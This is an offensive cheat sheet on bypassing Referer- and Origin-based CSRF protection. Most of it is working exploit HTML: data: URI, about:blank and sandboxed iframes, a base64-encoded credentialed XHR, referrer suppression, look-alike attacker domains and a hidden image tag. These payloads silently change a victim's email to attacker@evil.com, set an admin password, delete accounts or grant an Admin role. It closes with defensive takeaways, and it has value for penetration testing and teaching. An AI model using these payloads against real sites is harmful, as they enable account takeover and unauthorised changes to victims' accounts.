# Referer and Origin Header CSRF Protection Bypass

Header-based CSRF controls are weak: `Referer` can be stripped by browser; `Origin` can be forced to `null` via `data:` URI iframes. Regex validation additionally vulnerable to substring-match bypasses.

## Indicators

- State-changing POST/GET with no CSRF token in body or custom header
- Replaying with `Referer` removed → 200 OK (server fails open)
- Replaying with foreign `Referer`/`Origin` → 403 (confirms check exists)
- Replaying with `Origin: null` → 200 OK (null origin whitelisted)
- Request succeeds with `Referer` on attacker domain whose hostname/path contains expected target string
- Endpoint accepts `application/x-www-form-urlencoded` in addition to `application/json`

---

## Variant 1: Blank Referer via `data:` URI or `about:blank` Iframe

Requests from `data:` URIs or `about:blank` carry no `Referer` and `Origin: null`. Fail-open servers → bypassed.

**Test sequence:**
1. Remove `Referer` → 200 OK = fail-open
2. Foreign `Referer` → 403 = check exists
3. Proceed with `data:`/`about:blank` exploit

### Exploit — `data:` URI iframe

```html
<iframe src='data:text/html,
<html>
<head>
<script>
function doit() { document.getElementById("csrfForm").submit(); }
setTimeout(doit, 2000);
</script>
</head>
<body>
<div style="display:none;">
    <iframe id="target" name="target"></iframe>
    <form id="csrfForm"
          action="https://target.example.com/account/settings"
          method="POST"
          target="target">
        <input type="hidden" name="email" value="attacker@evil.com">
    </form>
</div>
</body>
</html>'></iframe>
```

### Exploit — `about:blank` with dynamic injection

```html
<html>
<head>
<script>
function load() {
    var postdata =
        '<form id="csrf" method="POST" enctype="text/plain" ' +
        'action="https://target.example.com/api/s/default/cmd/sitemgr">' +
        '<input type="hidden" name=\'json={"name":"admin","x_password":"pwned","email":"attacker@evil.com","cmd":"set-self"}\' value="" />' +
        '</form>';
    top.frames[0].document.body.innerHTML = postdata;
    top.frames[0].document.getElementById('csrf').submit();
}
</script>
</head>
<body onload="load()">
<iframe src="about:blank" id="noreferer"></iframe>
</body>
</html>
```

### Exploit — `<meta name="referrer">` suppression

```html
<html>
  <head>
    <meta name="referrer" content="never">
  </head>
  <body>
    <script>history.pushState('', '', '/')</script>
    <form action="https://target.example.com/account/delete" method="POST" id="csrfForm">
      <input type="hidden" name="confirm" value="yes" />
    </form>
    <script>document.getElementById('csrfForm').submit();</script>
  </body>
</html>
```

---

## Variant 2: Null Origin via Sandboxed `data:` URI

Requests from `data:` URIs and sandboxed iframes carry `Origin: null`. If server whitelists `null` → full CSRF possible.

**Test sequence:**
1. `Origin: https://attacker.com` → 403 = validation exists
2. `Origin: null` → 200 OK = null whitelisted
3. Remove `Origin` → 200 OK = fail-open

### Exploit — XHR in base64 `data:` iframe

```html
<html>
  <body>
    <iframe src="data:text/html;base64,PHNjcmlwdD4KZnVuY3Rpb24gc3VibWl0UmVxdWVzdCgpIHsKICAgIHZhciB4aHIgPSBuZXcgWE1MSHR0cFJlcXVlc3QoKTsKICAgIHhoci5vcGVuKCJQT1NUIiwgImh0dHBzOi8vd3d3LnRhcmdldC5leGFtcGxlLmNvbS9hcGkvdjEuMC9hY2NvdW50cy9sb2dpbi9ieS1yZW1vdGUvdmVyaWZ5IiwgdHJ1ZSk7CiAgICB4aHIuc2V0UmVxdWVzdEhlYWRlcigiQ29udGVudC1UeXBlIiwgImFwcGxpY2F0aW9uL3gtd3d3LWZvcm0tdXJsZW5jb2RlZCIpOwogICAgeGhyLndpdGhDcmVkZW50aWFscyA9IHRydWU7CiAgICB4aHIuc2VuZCgiZmFzdExvZ2luQ29kZT1UT0tFTl9IRVJFIik7Cn0Kc3VibWl0UmVxdWVzdCgpOwo="></iframe>
  </body>
</html>
```

Base64 decodes to:
```javascript
function submitRequest() {
    var xhr = new XMLHttpRequest();
    xhr.open("POST", "https://www.target.example.com/api/v1.0/accounts/login/by-remote/verify", true);
    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
    xhr.withCredentials = true;
    xhr.send("fastLoginCode=TOKEN_HERE");
}
submitRequest();
```

### Exploit — Sandboxed iframe

```html
<iframe sandbox="allow-scripts allow-forms"
        src="data:text/html,
  <form action='https://target.example.com/account/settings' method='POST'>
    <input type='hidden' name='email' value='attacker@evil.com'>
    <script>document.forms[0].submit();</script>
  </form>
"></iframe>
```

---

## Variant 3: Referer Regex Substring Bypass via Attacker Domain

**Vulnerable patterns:**
```python
if "target.example.com" in referer: pass  # Python contains check
if re.search(r"target\.example\.com", referer): pass  # unanchored regex
```

**Bypass domain patterns:**

| Attacker Domain | Bypasses Check For |
|---|---|
| `target.example.com.attacker.com` | `target.example.com` substring |
| `app.target.example.com.evil.com` | `app.target.example.com` substring |
| `attackertarget.example.com` | Suffix contains check |

```html
<!-- Hosted at https://target.example.com.attacker.com/csrf.html -->
<html>
  <body>
    <form action="https://target.example.com/account/settings" method="POST">
      <input type="hidden" name="email" value="attacker@evil.com">
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

---

## Variant 4: Referer Path-Spoofing

Server validates Referer by checking whether it contains specific URL string (path included). Host CSRF at attacker URL where path reproduces expected string.

```
Test 4: Referer: https://attacker.com/target.example.com/profile/profile-edit.jsp.html → 200 OK
```

```
attacker.com/
└── target.example.com/
    └── profile/
        └── profile-edit.jsp.html   ← CSRF payload hosted here
```

---

## Variant 5: GET-Based State Change

```html
<img src="https://target.example.com/onboarding/AddUserRole/1234?role=Admin"
     style="display:none">
```

---

## Bypass Technique Comparison

| Bypass | Attacker URL Structure | Works When |
|---|---|---|
| Substring domain match | `https://target.example.com.evil.com/path` | Regex/contains checks domain only |
| Path spoofing | `https://evil.com/target.example.com/expected/path` | Contains checks full URL |
| Null Referer (fail-open) | `data:` URI or `about:blank` iframe | Server allows missing Referer |
| Meta referrer suppression | `<meta name="referrer" content="no-referrer">` | Server allows missing Referer |
| HTTPS→HTTP downgrade | HTTPS attacker page → HTTP target | Browser strips Referer on scheme downgrade |

## Key Takeaways

- **Referer/Origin validation is not CSRF protection.** Both can be stripped, suppressed, or spoofed.
- **Fail-open is critical flaw.** If absent header permitted, blank-bypass works.
- **`null` is not safe origin.** `data:` URIs, sandboxed iframes, and some redirects produce `Origin: null`.
- **String-contains regex exploitable.** Any `contains` or unanchored regex bypassed via embedding expected string.
- **CORS ≠ CSRF protection.** CORS prevents reading cross-origin responses, not sending cross-origin requests.
- **Content-Type switching bypasses preflight.** `application/json` → `application/x-www-form-urlencoded` = simple request.
- **GET-based state changes need no bypass.** Image tags = zero-interaction.
